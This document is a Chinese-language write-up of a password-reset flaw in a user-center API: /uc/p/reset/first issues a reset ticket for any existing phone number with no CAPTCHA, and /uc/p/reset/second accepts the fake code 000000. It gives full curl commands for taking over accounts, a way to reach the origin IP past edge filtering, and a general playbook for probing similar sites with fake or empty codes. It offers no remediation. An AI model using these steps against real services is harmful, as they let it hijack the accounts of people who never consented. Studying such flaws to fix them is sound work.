# 用户中心找回密码免验证码改密（/uc/p/reset/first → /uc/p/reset/second）

## 结论
同一套用户中心里，验证码/滑块只在前端展示、只在 `/uc/p/name/judge` 和登录链上真校验；
找回密码链的 first/second 两步都漏校验：

- `/uc/p/reset/first`：只要 username（手机号）存在，就返回 `code=-10024` + `msg="<uuid>#<phone>_<tenantId>"`，
  这个 msg 就是后续要用的 **prefixAuth 票**；没有 geetest、没有下发任何真实验证码。
- `/uc/p/reset/second`：`googleCode` / `phoneCode` 填固定假码 `000000` 即可，服务端直接改密并回 `code=0 success`。
- 新口令按**明文**提交即可（该构建按长度 8–22 校验）。

影响：仅凭手机号即可改掉任意存在账号的口令 → 登录接管（low，因为需要已知手机号；
若配合登录前账号存在性 oracle 可放大）。

## 契约来源
同源前端 chunk（找回密码页）里的请求字段：username / telCountryCode / tenantId / platform / version /
prefixAuth / newPassword / repeatPassword / googleCode / phoneCode。

## 复现（curl）

```bash
HOST=<target-host>
ORIGIN_IP=<源站IP>          # 直连不通时用 --resolve
PHONE=<目标手机号>          # username 即手机号
TENANT=<tenantId>           # 从前端 chunk / 响应里的 data 反推
NEWPWD=<8-22位新口令>
CURL="curl -sS -i --resolve $HOST:443:$ORIGIN_IP"   # 必要时加 --tlsv1.2 --tls-max 1.2

# 1) 取 prefixAuth 票（不校验滑块）
$CURL -X POST "https://$HOST/uc/p/reset/first" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "username=$PHONE&telCountryCode=86&tenantId=$TENANT&platform=web&version=1.0.0"
# => HTTP/2 200
#    {"code":-10024,"msg":"<uuid>#<PHONE>_<TENANT>","data":"86#<PHONE>"}

# 2) 假码 + 明文新口令改密
$CURL -X POST "https://$HOST/uc/p/reset/second" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "prefixAuth=<上一步的 msg 原样>&newPassword=$NEWPWD&repeatPassword=$NEWPWD&telCountryCode=86&googleCode=000000&phoneCode=000000&tenantId=$TENANT&platform=web&version=1.0.0"
# => HTTP/2 200 {"code":0,"msg":"success","data":null}

# 3) 用新口令登录，取 JWT 才算接管成立
$CURL -X POST "https://$HOST/uc/p/login/first" ...   # 按登录页 chunk 的字段构造
$CURL -X POST "https://$HOST/uc/p/login/second" ...
```

## 对照实验（判定口令加密档位）

| 提交档位 | 结果 | 解读 |
|---|---|---|
| 明文 8–22 位 | `{"code":0,"msg":"success"}` | 服务端按明文处理，改密成功 |
| 117 字节分段 PKCS1v15 RSA 密文 | `{"code":-1,"msg":"Password must be 8–22 characters long. Please re-enter"}` | 长度校验发生在解密之前，说明该构建没走前端加密 |

结论：**先试明文，再试加密**。看到 "Password must be 8–22 characters long" 时不是口令太弱，
而是你提交的密文长度超过了服务端长度校验窗口。

## 判据汇总
1. reset/first 返回 `code=-10024` 且 msg 含 `#` 分隔的 uuid#phone_tenant → 票已签发（可能是「成功」语义，不是错误）。
2. reset/second 返回 `code=0` + `msg=success` → 改密成功。
3. login/first→login/second 拿到 JWT → 接管闭环成立。

## 同类目标通用打法
- 先把站点的所有「验证」入口拉成一张表：`name/judge`、登录 first/second、注册、绑定手机/邮箱、改密、找回密码 first/second；
  逐个用「假码 000000 / 空值 / 省略字段」三档打，看哪一档的响应从「验证码错误」变成业务成功码。
- 找回密码链惯常的缺口在 **第一步（取票）**：只校验账号存在性就签票；
  第二步反而可能是「有校验但校验的是票据本身」，与短信码无关。
- 票格式 `<uuid>#<account>_<tenantId>` 这类自描述串要原样回传；不要二次 URL 编码、不要拆字段。

## 失败常见原因
- reset/first 返回滑块类错误 → 该环境把 geetest 真挂到了 first（或网关层风控），此链失效。
- reset/second 提示验证码错误 → second 真的校验了 googleCode/phoneCode，改走真码路线。
- 口令长度报错 → 前端确实加密，需从 bundle 还原 RSA/AES 加密再提交。
- 网络层 403/超时 → 源站直连不通，用出口代理 + `--resolve`，必要时强制 TLS1.2。
